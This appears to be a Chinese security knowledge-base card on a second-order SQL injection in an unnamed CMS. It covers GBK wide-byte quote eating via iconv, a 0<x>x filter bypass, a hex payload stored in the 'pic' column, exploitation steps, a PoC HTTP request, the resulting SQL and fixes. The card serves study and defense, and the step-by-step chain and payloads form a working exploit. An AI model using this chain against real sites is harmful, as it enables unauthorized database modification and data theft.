---
id: web-generic-sqli-cms-oncejob-second-order-pic-iconv-quote-eat-update
title: 某 CMS 二次注入：add_action 先借 iconv(utf-8→gbk) 的 0x5C 吃掉 FormatValues 单引号改写 UPDATE SET 子句，0<x>x 绕 0x→Ox 以十六进制把 payload 存入 pic，二次请求 pic 留空回填库值触发 UPDATE 注入回显 version()/user()
type: scenario
domain: web
path: web/generic/sqli
technique: cms-oncejob-second-order-pic-iconv-quote-eat-update
tags:
- sqli
- second-order
- php
- cms
- iconv
- gbk
- wide-byte
- update
- hex
- filter-bypass
- quote-escape
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1475
  verified_at: '2026-12-21T14:58:43+08:00'
  notes: 已对照原文与图 01-03 核对：首包 UPDATE 中 three_cityid 出现乱码+多个反斜杠、address 接管 SET、pic=0x757365722829 十六进制字面量、edate=1612075302# 注释，二次 UPDATE 为 pic 空串回填后 qq=version(), email=user() where 1#，详情页回显 user()=root@localhost、version()=5.5.53，均与正文一致。首包请求体为按图 01/正文重建并已在正文注明；过滤顺序（0x→Ox 先于 strip_tags，0<x>x 还原）与 iconv 0x5C 说明与原文一致。无 CVE、原文未给版本故 affected_versions 留空；domain=web 为 path 首段；dedup 复核（排除自匹配）无同链卡。
url: /docs/web/generic/sqli/web-generic-sqli-cms-oncejob-second-order-pic-iconv-quote-eat-update/
draft: false
kb_aliases:
- 某 CMS 二次注入
- add_action 二次注入
- once_job pic 二次注入
- iconv GBK 吃引号 UPDATE 注入
- FormatValues 单引号包裹 UPDATE
- 0<x>x 绕 0x→Ox
- pic 回填二次 SQL 注入
- 二次注入 回显 version user
---

## 一句话结论

某 CMS 的 `add_action`（一次性任务，原文正文写作 job_one 表、`UpdateOncejob` 代码为 `once_job` 表）在 `id>=1` 且密码匹配时，把库中 `pic` 与 POST 字段组装 `$data`，经 `FormatValues` 给每个值套上单引号后拼进 `UPDATE`（此前 `$_POST = yun_iconv('utf-8','gbk', $_POST)` 做过 UTF-8→GBK 转码）：攻击者先用 `three_cityid` = `711` + UTF-8 字符 `\xe98ca6`（U+9326）+ `\`，经转义与 iconv 得到三个连续 0x5C，使 `FormatValues` 加的闭合单引号被转义「吃掉」，由 `address` 字段接管 SET 子句，再用 `0<x>x` 绕过 `"0x"=>"Ox"` 替换（随后 `strip_tags` 还原 `0x`）把十六进制形式写入的 payload `', qq=version(), email=user() where 1#` 存进 `pic` 列；第二次请求把 `pic` 留空，代码用库里的 `$arr['pic']` 回填 `$data['pic']`，被 `FormatValues` 重新单引号包裹后拼入 UPDATE → 二次 SQL 注入，`qq=version(), email=user()` 的结果（`5.5.53`、`root@localhost`）直接在详情页回显。

## 原理

- **入口与数据流**（`add_action` 关键片段）：
  ```php
  $_POST=$this->post_trim($_POST);
  $_POST['mans'] = (int)$_POST['mans'];
  $_POST = yun_iconv('utf-8','gbk',$_POST);          // 全 POST 值 utf-8 -> gbk
  ...
  $password=md5(trim($_POST['password']));
  ...
  $id=intval($_POST['id']);
  if($id<1){ ... } else {
      $arr=$TinyM->GetOncejobOne(array('id'=>$id,'password'=>$password),array('field'=>'pic,id'));
      if($arr['id']){
          $data['mans']=$_POST['mans']; ... $data['three_cityid']=$_POST['three_cityid'];
          $data['address']=$_POST['address']; ... $data['status']=...; $data['password']=$password; $data['edate']=$_POST['edate'];
          if ($_POST['pic']!=''){ $data['pic']=$_POST['pic']; } else { $data['pic']=$arr['pic']; }   // 二次注入点：库值回填
          $nid=$TinyM->UpdateOncejob($data,array("id"=>$id));
      }
  }
  ```
  - `yun_iconv($in,$out,$str)`：对数组每个值做 `iconv($in_charset,$out_charset,$v)`。
  - `UpdateOncejob` → `FormatValues($Values)`：key 匹配 `^[a-zA-Z0-9_]+$` 且非纯数字时 `$ValuesStr .= ',`'.$k.'`=\''.$v.'\'';`——值只被单引号包裹、原样拼接，不做转义。
  - `DB_update_all($tablename,$value,$where)`：`$SQL = "UPDATE `".$this->def.$tablename."` SET $value WHERE ".$where; $this->db->query("set sql_mode=''"); return $this->db->query($SQL);`
- **为什么能从 `three_cityid` 逃出单引号**（先转义、后 iconv 造成 0x5C 配对改变，属宽字节类）：
  - 该 CMS 直接把单引号逃逸做不现实（单引号传进去先转义，然后被替换成中文）。
  - 选 `three_cityid` 的值以 UTF-8 `\xe98ca6`（→ GBK `\xe55c`，尾字节 0x5C）+ 反斜杠 `\` 结尾：即 `\xe98ca65c`。
  - 先经转义：反斜杠被转义为 `\\` → `\xe98ca65c5c`。
  - 再经 `yun_iconv('utf-8','gbk')`：`\xe98ca6` → `\xe55c`，后两个 5C 保留 → `\xe55c5c5c`（三个连续 0x5C）。
  - `FormatValues` 再在两侧套 `'…'`；数据库连接 `character_set_client=binary`，MySQL 逐字节解析：`5C 5C` 是转义后的普通反斜杠，最后一个 `5C` 把 `FormatValues` 加的闭合单引号转义掉（吃掉）→ 字符串不闭合、继续把后面的 `,`address`=` 吞进取值，直到 `address` 值的起始引号才闭合 → `address` 的内容作为原始 SQL 接管，原文图 01 记录为 `three_cityid`='711\xE5\\\',`address`=',`pic`=0x757365722829,...
- **关键字/0x 过滤与绕过**（`db.safety.php` 流程）：
  - 控制字符只删 `\x00-\x08\x0b-\x0c\x0e-\x19`，高位字节一律不管（保留 GBK 字节）。
  - `preg_match("/select|insert|update|delete|load_file|outfile/is", $str)` 与 `$str2` 命中即 `exit(safe_pape())`；另有对关键字的中文替换/拦截（360waf 等）。
  - `"0x"=>"Ox"` 替换十六进制前缀，之后才做 `strip_tags`。
  - 绕过：注入内容用**十六进制字面量**（不含关键字）；`0x` 写成 `0<x>x`——`"0x"=>"Ox"` 匹配不到，随后的 `strip_tags` 把 `<x>` 去掉还原成 `0x`。
  - 例：`pic`=0x757365722829 = `user()`（探测），`0x272c2071713d76657273696f6e28292c20656d61696c3d757365722829207768657265203123` = `', qq=version(), email=user() where 1#`。
- **二次注入**：
  - 首包把 `pic` 写成十六进制字面量 → `pic` 列存下字符串 `', qq=version(), email=user() where 1#`（语句尾部用 `#` 注释掉原 WHERE/剩余内容）。
  - 第二个请求 `pic` 留空 → `$data['pic']=$arr['pic']`（库值回填）→ `FormatValues` 生成 `` `pic`='', qq=version(), email=user() where 1#' `` → 执行 `UPDATE`（图 02）：`qq=version()`、`email=user()` 写入该行，`where 1#` 注释原条件。
  - 结果在页面回显（图 03：邮箱 `root@localhost`、QQ `5.5.53`）——可以换成任意表达式/子查询读取或改写数据。
- **请求形态**：原表单是 `multipart/form-data`，为传 UTF-8 字节 `\xe98ca6` 等，改 Content-Type 为 `application/x-www-form-urlencoded`，把表单键值改写成 `key=value` 的 URL 编码形式。
- **根因组合**：① 先转义后 iconv（0x5C 配对错位）；② `FormatValues` 只套单引号不转义；③ `pic` 回填把库数据当 SQL 片段再次拼接；④ 过滤顺序（`0x`→`Ox` 先于 `strip_tags`）可绕。

## 触发条件

- 目标为运行该 CMS 的站点，`add_action` 可访问；能提供 `id>=1` 的 once_job 记录及对应 `password`（`GetOncejobOne(array('id'=>$id,'password'=>$password))` 命中）。
- POST 值先转义、后经 `yun_iconv('utf-8','gbk')` 转码，`FormatValues` 单引号包裹后直拼 UPDATE。
- 数据库 `character_set_client=binary`（原文环境），使三个 0x5C 的字节配对按原文方式生效。
- 过滤可绕：`"0x"=>"Ox"` 之后才 `strip_tags`，`0<x>x` 可还原 `0x`；关键字正则不含其他拦截。
- 能改请求为 `application/x-www-form-urlencoded` 传递 URL 编码的 UTF-8 字节。
- 二次注入需第二次请求 `pic` 为空，触发 `$data['pic']=$arr['pic']` 回填。

## 利用步骤

1. 打开 `add_action` 对应表单，确定合法 `id`（≥1）与 `password`（md5 后与库中一致），先正常提交观察。
2. 构造首包（改为 `application/x-www-form-urlencoded`，各字段 URL 编码）：
   - 常规：`id`、`password`、`mans=0`、`title=11` 等；
   - `three_cityid=711` + `%E9%8C%A6`（`\xe98ca6`）+ `%5C`（`\`）；
   - `address` = `,`pic`=0x272c2071713d76657273696f6e28292c20656d61696c3d757365722829207768657265203123,`status`=0,`password`=0x<md5 值十六进制>,`edate`=1612075302#`（`0x` 实际写成 `0<x>x`；原文图 01 记录为 `pic`=0x757365722829、`status`=0、`password`=0x3432...、`edate`=1612075302#，为用户()/版本探测的对应形态）。
3. 首包执行后，`pic` 列被写成 `', qq=version(), email=user() where 1#`（十六进制字面量解出的字符串）；`#` 注释掉原 SQL 剩余部分。
4. 发第二个请求（同 `id`/`password`），**`pic` 留空**（或空串）：`$data['pic']=$arr['pic']` → 生成的 UPDATE 为 `` `pic`='', qq=version(), email=user() where 1#' WHERE 1 and `id`='2' ``（原文图 02）。
5. 数据库执行后该行 `qq`=`version()`、`email`=`user()`；查看该记录详情页，回显 邮箱 `root@localhost`、QQ `5.5.53`（原文图 03）。可把表达式换成子查询/其它函数读取数据。

## PoC

```http
POST /<add_action 入口> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

id=2&password=<md5>&mans=0&title=11&...&three_cityid=711%E9%8C%A6%5C&address=,%60pic%60=0%3Cx%3Ex272c2071713d76657273696f6e28292c20656d61696c3d757365722829207768657265203123,%60status%60=0,%60password%60=0%3Cx%3E34323937663462313935353233353332343335363233343339373339396437613933,%60edate%60=1612075302#
```

```text
# 首包后的 SQL（原文图 01 形态）：
UPDATE once_job SET
`mans`='0',`title`='11',...,`cityid`='343',
`three_cityid`='711\xE5\\\',`address`=',`pic`=0x757365722829,`status`=0,`password`=0x3432393766...,`edate`=1612075302#', `status`='0', ...

# 二次请求（pic 留空）后的 SQL（原文图 02）：
UPDATE once_job SET ...,`three_cityid`='711',`address`='',`status`='0',`password`='4297f44b13955235245b2497399d7a93',`edate`='1512110345',`ctime`='1506753545',
`pic`='', qq=version(), email=user() where 1#' WHERE 1 and `id`='2'

# 回显（原文图 03）：邮箱：root@localhost  QQ：5.5.53
```

说明：原文因「相关规定」没有贴出完整请求（请求体以首包 SQL 记录与二次 UPDATE 记录为准）；上面 URL 编码的 `0<x>x` 写成 `0%3Cx%3Ex`，若过滤对 `%` 解码后再处理则按原文 `0<x>x` 原样送。`\xe98ca6` 也可换 GBK 表里其他尾字节为 0x5C 的 UTF-8 字符。

## 变体与关联

- 同类 iconv 宽字节机理：[[web-generic-sqli-iconv-utf8-to-gbk-wide-byte-unserialize-bypass]]（UTF-8 转义后 iconv('utf-8','gbk') 的 0x5C 宽字节 + unserialize/base64 绕过全局过滤）——本卡是该机理在该 CMS `add_action` UPDATE 场景的应用，且用 `錦`+`\` 让闭合引号被"吃掉"并衔接二次注入，链与入口不同。
- 通用二次注入：[[web-generic-sqli-second-order-injection]]；会话字段二次注入见 [[web-generic-sqli-session-username-db-value-second-order-or-one]]。
- 十六进制/关键字过滤绕过：[[web-generic-sqli-waf-newline-keyword-split-hex]]。
- 变体：`0x` 换写成 `0<x>x`/`0<xx>x` 等可被 strip_tags 去掉的标签；payload 换 `qq=(select ...)`、`email=@@version`；二次触发器也可用其它"为空则回填 DB 值"的字段；首注也可以直接写 `pic`=`0x...` 而非改写整个 SET 子句（需处理其后字段引号）。
- 边界：数据库非 `character_set_client=binary`、连接字符集为 utf8、过滤在 iconv 之后再做字符集感知转义、`FormatValues` 透露值转义、`pic` 不回填库值、或升级修复 `0x`/strip_tags 顺序与全局变量处理时，该链不成立。

## 检测与防御

- 修复：参数化查询/预处理语句；统一数据库连接字符集为 utf8mb4（不做运行时 iconv 转码）；对值使用 `mysqli_real_escape_string`（在正确字符集下）而非仅套单引号；不要从库中回填数据后再拼 SQL（`pic` 回填是二次注入点）。
- 过滤：`0x`/`Ox`/strip_tags 的顺序并不能防注入（别依赖黑名单）；关键字正则对 hex 无效。
- 检测：`add_action` 请求中 `three_cityid` 含非 ASCII 高字节（如 `%E9%8C%A6`）、`address` 以 `,` 开头且含 `` `pic`= ``/`0x`/`0<x>x`/`#`；SQL 日志中 UPDATE 的 `three_cityid` 出现乱码+多个反斜杠、SET 子句出现 `0x` 字面量、`#` 注释、`version()`/`user()` 等函数；`pic` 列出现以 `',` 开头的异常内容。
- 检测二次来源：关注读取数据库字段直接拼入 UPDATE 的代码路径（`$arr['pic']`）。
